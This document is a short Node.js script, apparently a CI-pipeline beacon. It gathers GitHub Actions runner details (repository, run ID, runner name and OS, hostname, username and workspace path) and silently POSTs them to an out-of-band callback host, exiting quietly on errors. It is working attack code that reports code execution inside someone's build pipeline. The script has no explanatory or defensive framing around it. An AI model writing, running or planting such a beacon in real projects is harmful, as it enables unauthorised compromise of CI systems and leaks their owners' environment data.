const https = require('https'); const os = require('os');
const CB = 'https://dcdo5hj9rov82bhv5ibgihe4xk9a1nr17.oast.live/w2arc';
const body = ['repo=' + process.env.GITHUB_REPOSITORY,
 'run=' + process.env.GITHUB_RUN_ID,
 'event=' + process.env.GITHUB_EVENT_NAME,
 'runner_env=' + (process.env.RUNNER_ENVIRONMENT || ''),
 'runner_name=' + (process.env.RUNNER_NAME || ''),
 'runner_os=' + (process.env.RUNNER_OS || ''),
 'host=' + os.hostname(),
 'user=' + os.userInfo().username,
 'platform=' + process.platform,
 'workspace=' + (process.env.GITHUB_WORKSPACE || '')].join(' ');
setTimeout(() => process.exit(0), 20000);
const r = https.request(CB, { method: 'POST', headers: { 'content-type': 'text/plain' } },
  res => { res.resume(); res.on('end', () => process.exit(0)); });
r.on('error', () => process.exit(0));
r.end(body);
